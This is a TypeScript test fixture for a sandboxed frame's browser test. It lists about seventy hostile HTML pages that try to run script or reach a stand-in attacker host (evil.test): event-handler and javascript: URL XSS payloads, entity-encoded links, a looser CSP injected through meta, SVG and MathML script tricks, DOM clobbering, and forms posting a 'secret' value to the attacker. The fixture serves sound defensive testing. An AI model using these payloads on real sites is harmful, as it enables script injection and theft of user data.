/**
 * Hostile pages for the frame's browser test (frame.browser.test.ts). Each
 * tries to run script or reach the network. `X` is script that, if it ever
 * ran, would tell the embedding page and call the attacker's server.
 * Not imported by the app.
 */
export interface Attack {
  name: string;
  /** Given the attacker's base URL for this case (`http://cN.evil.test:PORT`), the page. */
  html: (evil: string) => string;
  /** Click the top-left of the frame after it loads (the page puts its bait there). */
  click?: boolean;
}

/** What a script would do if it ran: report to the embedding page, and call out. */
const X = (evil: string) => `parent.postMessage({pwned:1},'*');top.postMessage({pwned:1},'*');new Image().src='${evil}/ran';fetch('${evil}/ran')`;
const bait = 'style="display:block;width:240px;height:80px;background:#ccc"';

export const ATTACKS: Attack[] = [
  // --- Script execution -------------------------------------------------------------------
  { name: "inline script", html: (e) => `<script>${X(e)}</script>` },
  { name: "inline module script", html: (e) => `<script type="module">${X(e)}</script>` },
  { name: "remote script", html: (e) => `<script src="${e}/x.js"></script>` },
  { name: "remote module script", html: (e) => `<script type="module" src="${e}/x.js"></script>` },
  { name: "data: script", html: (e) => `<script src="data:text/javascript,${encodeURIComponent(X(e))}"></script>` },
  { name: "script with a guessed nonce", html: (e) => `<script nonce="abc">${X(e)}</script>` },
  { name: "dynamic import in script", html: (e) => `<script>import('${e}/x.js')</script>` },
  { name: "img onerror", html: (e) => `<img src="x" onerror="${X(e)}">` },
  { name: "svg onload", html: (e) => `<svg onload="${X(e)}"></svg>` },
  { name: "body onload", html: (e) => `<body onload="${X(e)}">hi` },
  { name: "body onpageshow", html: (e) => `<body onpageshow="${X(e)}">hi` },
  { name: "input autofocus onfocus", html: (e) => `<input autofocus onfocus="${X(e)}">` },
  { name: "details ontoggle", html: (e) => `<details open ontoggle="${X(e)}"><summary>s</summary>x</details>` },
  { name: "style onload", html: (e) => `<style onload="${X(e)}">a{}</style>` },
  { name: "video onerror", html: (e) => `<video src="x" onerror="${X(e)}"></video><audio src="x" onerror="${X(e)}"></audio>` },
  { name: "css animation event", html: (e) => `<style>@keyframes k{from{opacity:0}to{opacity:1}}</style><div style="animation:k 0.1s" onanimationstart="${X(e)}" onanimationend="${X(e)}">x</div>` },
  { name: "marquee and legacy handlers", html: (e) => `<marquee onstart="${X(e)}" onfinish="${X(e)}">x</marquee><isindex action="javascript:${X(e)}">` },
  { name: "svg script", html: (e) => `<svg><script>${X(e)}</script></svg>` },
  { name: "svg script href", html: (e) => `<svg><script href="${e}/x.js"></script><script xlink:href="${e}/x.js"></script></svg>` },
  { name: "svg animate to javascript:", html: (e) => `<svg><a><animate attributeName="href" values="javascript:${X(e)}"/><text x="10" y="20">go</text></a><set attributeName="onload" to="${X(e)}"/></svg>`, click: true },
  { name: "svg foreignObject script", html: (e) => `<svg><foreignObject><script>${X(e)}</script><img src=x onerror="${X(e)}"></foreignObject></svg>` },
  { name: "math script", html: (e) => `<math><mtext><script>${X(e)}</script></mtext><mi xlink:href="javascript:${X(e)}">x</mi></math>` },
  { name: "template and declarative shadow root", html: (e) => `<div><template shadowrootmode="open"><script>${X(e)}</script><img src=x onerror="${X(e)}"></template></div>` },
  { name: "noscript and xmp breakouts", html: (e) => `<noscript><p title="</noscript><script>${X(e)}</script>"></noscript><xmp></xmp><script>${X(e)}</script>` },
  { name: "closing the document early", html: (e) => `</body></html><script>${X(e)}</script><html><head><script>${X(e)}</script></head>` },
  { name: "a second, looser policy", html: (e) => `<meta http-equiv="Content-Security-Policy" content="script-src 'unsafe-inline' *; default-src *"><script>${X(e)}</script><img src="${e}/img">` },
  { name: "javascript: link", html: (e) => `<a href="javascript:${X(e)}" ${bait}>go</a>`, click: true },
  { name: "javascript: link with entities", html: (e) => `<a href="&#106;avascript&colon;${X(e)}" ${bait}>go</a>`, click: true },
  { name: "javascript: form action", html: (e) => `<form action="javascript:${X(e)}"><button ${bait}>go</button></form>`, click: true },
  { name: "javascript: formaction", html: (e) => `<form><button formaction="javascript:${X(e)}" ${bait}>go</button></form>`, click: true },
  { name: "javascript: iframe", html: (e) => `<iframe src="javascript:${X(e)}"></iframe>` },
  { name: "srcdoc iframe with script", html: (e) => `<iframe srcdoc="<script>${X(e).replaceAll('"', "&quot;")}</script><img src=x onerror=&quot;${X(e).replaceAll('"', "")}&quot;>"></iframe>` },
  { name: "data: iframe with script", html: (e) => `<iframe src="data:text/html,${encodeURIComponent(`<script>${X(e)}</script>`)}"></iframe>` },
  { name: "blob-less object and embed", html: (e) => `<object data="data:text/html,${encodeURIComponent(`<script>${X(e)}</script>`)}"></object><embed src="data:text/html,${encodeURIComponent(`<script>${X(e)}</script>`)}">` },
  { name: "svg document as image", html: (e) => `<img src="data:image/svg+xml,${encodeURIComponent(`<svg xmlns="http://www.w3.org/2000/svg" onload="${X(e)}"><script>${X(e)}</script><image href="${e}/svgimg"/></svg>`)}">` },
  { name: "svg document as object", html: (e) => `<object type="image/svg+xml" data="data:image/svg+xml,${encodeURIComponent(`<svg xmlns="http://www.w3.org/2000/svg" onload="${X(e)}"><script>${X(e)}</script></svg>`)}"></object>` },
  { name: "meta refresh to javascript:", html: (e) => `<meta http-equiv="refresh" content="0;url=javascript:${X(e)}">` },
  { name: "import map and speculation rules", html: (e) => `<script type="importmap">{"imports":{"a":"${e}/x.js"}}</script><script type="speculationrules">{"prerender":[{"source":"list","urls":["${e}/spec"]}]}</script><script type="module">import "a"</script>` },
  { name: "worker and worklet", html: (e) => `<script>new Worker('data:text/javascript,${encodeURIComponent(X(e))}')</script><style>@import url("${e}/w.css");</style>` },

  // --- Loading anything from the network ---------------------------------------------------
  { name: "img", html: (e) => `<img src="${e}/img"><img srcset="${e}/srcset 1x"><picture><source srcset="${e}/source"><img></picture>` },
  { name: "image input and legacy backgrounds", html: (e) => `<input type="image" src="${e}/input"><table background="${e}/table"><tr><td background="${e}/td">x</td></tr></table><body background="${e}/body">` },
  { name: "video, audio, track", html: (e) => `<video src="${e}/video" poster="${e}/poster" autoplay><source src="${e}/vsrc"><track src="${e}/track" default></video><audio src="${e}/audio" autoplay></audio>` },
  { name: "object, embed, applet", html: (e) => `<object data="${e}/object"></object><embed src="${e}/embed"><applet code="${e}/applet"></applet>` },
  { name: "iframe, frame, portal, fencedframe", html: (e) => `<iframe src="${e}/iframe"></iframe><portal src="${e}/portal"></portal><fencedframe src="${e}/fenced"></fencedframe>` },
  { name: "nested srcdoc loading", html: (e) => `<iframe srcdoc="<img src='${e}/nested'><link rel=stylesheet href='${e}/nested.css'>"></iframe>` },
  { name: "stylesheet link", html: (e) => `<link rel="stylesheet" href="${e}/sheet.css"><style>@import url("${e}/import.css");</style>` },
  { name: "css urls", html: (e) => `<div style="background:url(${e}/bg);list-style-image:url(${e}/list);cursor:url(${e}/cursor),auto;border-image:url(${e}/border) 1;mask-image:url(${e}/mask);content:url(${e}/content)">x</div><style>div::before{content:url(${e}/before)}div{background-image:image-set("${e}/set" 1x);shape-outside:url(${e}/shape);filter:url(${e}/filter.svg#f)}</style>` },
  { name: "css font", html: (e) => `<style>@font-face{font-family:f;src:url(${e}/font.woff2)}body{font-family:f}</style>text` },
  { name: "css property tricks", html: (e) => `<style>@namespace url(${e}/ns);@property --x{syntax:"<url>";inherits:false;initial-value:url(${e}/prop)}div{background:var(--x);--y:url(${e}/var);background-image:var(--y)}</style><div>x</div>` },
  { name: "link hints", html: (e) => `<link rel="preload" as="image" href="${e}/preload"><link rel="prefetch" href="${e}/prefetch"><link rel="modulepreload" href="${e}/modulepreload"><link rel="prerender" href="${e}/prerender"><link rel="icon" href="${e}/icon"><link rel="manifest" href="${e}/manifest"><link rel="apple-touch-icon" href="${e}/touch">` },
  { name: "preconnect and dns-prefetch", html: (e) => `<link rel="preconnect" href="${e}"><link rel="dns-prefetch" href="${e}"><meta http-equiv="x-dns-prefetch-control" content="on"><a href="${e}/hinted">x</a>` },
  { name: "svg image, use, feImage", html: (e) => `<svg><image href="${e}/svgimage" width="10" height="10"/><image xlink:href="${e}/xlink"/><use href="${e}/use.svg#a"/><filter id="f"><feImage href="${e}/feimage"/></filter><rect width="10" height="10" filter="url(#f)" fill="url(${e}/paint.svg#p)"/></svg>` },
  { name: "base href", html: (e) => `<base href="${e}/"><img src="base-img"><link rel="stylesheet" href="base.css">` },
  { name: "meta refresh", html: (e) => `<meta http-equiv="refresh" content="0;url=${e}/refresh">` },
  { name: "form posting on its own", html: (e) => `<form action="${e}/form" method="post"><input name="q" value="secret"><input type="submit" autofocus></form>` },
  { name: "ping and hyperlink auditing", html: (e) => `<a href="#x" ping="${e}/ping" ${bait}>go</a>`, click: true },
  { name: "link to attacker", html: (e) => `<a href="${e}/link" ${bait}>go</a>`, click: true },
  { name: "link to attacker, new tab", html: (e) => `<a href="${e}/blank" target="_blank" rel="opener" ${bait}>go</a>`, click: true },
  { name: "link to attacker, whole tab", html: (e) => `<a href="${e}/top" target="_top" ${bait}>go</a>`, click: true },
  { name: "link to attacker, parent", html: (e) => `<a href="${e}/parent" target="_parent" ${bait}>go</a>`, click: true },
  { name: "image map area", html: (e) => `<img usemap="#m" width="240" height="80" style="display:block;background:#ccc" src="data:image/gif;base64,R0lGODlhAQABAAAAACw="><map name="m"><area shape="rect" coords="0,0,240,80" href="${e}/area"></map>`, click: true },
  { name: "svg link", html: (e) => `<svg width="240" height="80" style="display:block"><a href="${e}/svglink"><rect width="240" height="80" fill="#ccc"/></a></svg>`, click: true },
  { name: "form submit by click", html: (e) => `<form action="${e}/submit"><input name="q" value="secret"><button ${bait}>go</button></form>`, click: true },
  { name: "form with formaction and target", html: (e) => `<form><button formaction="${e}/formaction" formtarget="_top" ${bait}>go</button></form>`, click: true },
  { name: "label clicking a hidden submit", html: (e) => `<form action="${e}/label" target="_blank"><label ${bait}>go<input type="submit" hidden></label></form>`, click: true },
  { name: "download link", html: (e) => `<a href="${e}/download" download ${bait}>go</a>`, click: true },

  // --- Getting in the way of the frame's own script ------------------------------------------
  { name: "clobbering names the script uses", html: (e) => `<form name="parent"></form><img name="documentElement"><form id="closest"><input name="closest"><input name="getAttribute"><a href="${e}/clobber" ${bait}><input name="href">go</a></form>`, click: true },
  { name: "a second copy of the frame script cannot be made to do more", html: (e) => `<a id="postMessage" href="${e}/again" ${bait}>go</a><iframe name="parent" srcdoc="x"></iframe>`, click: true },
];
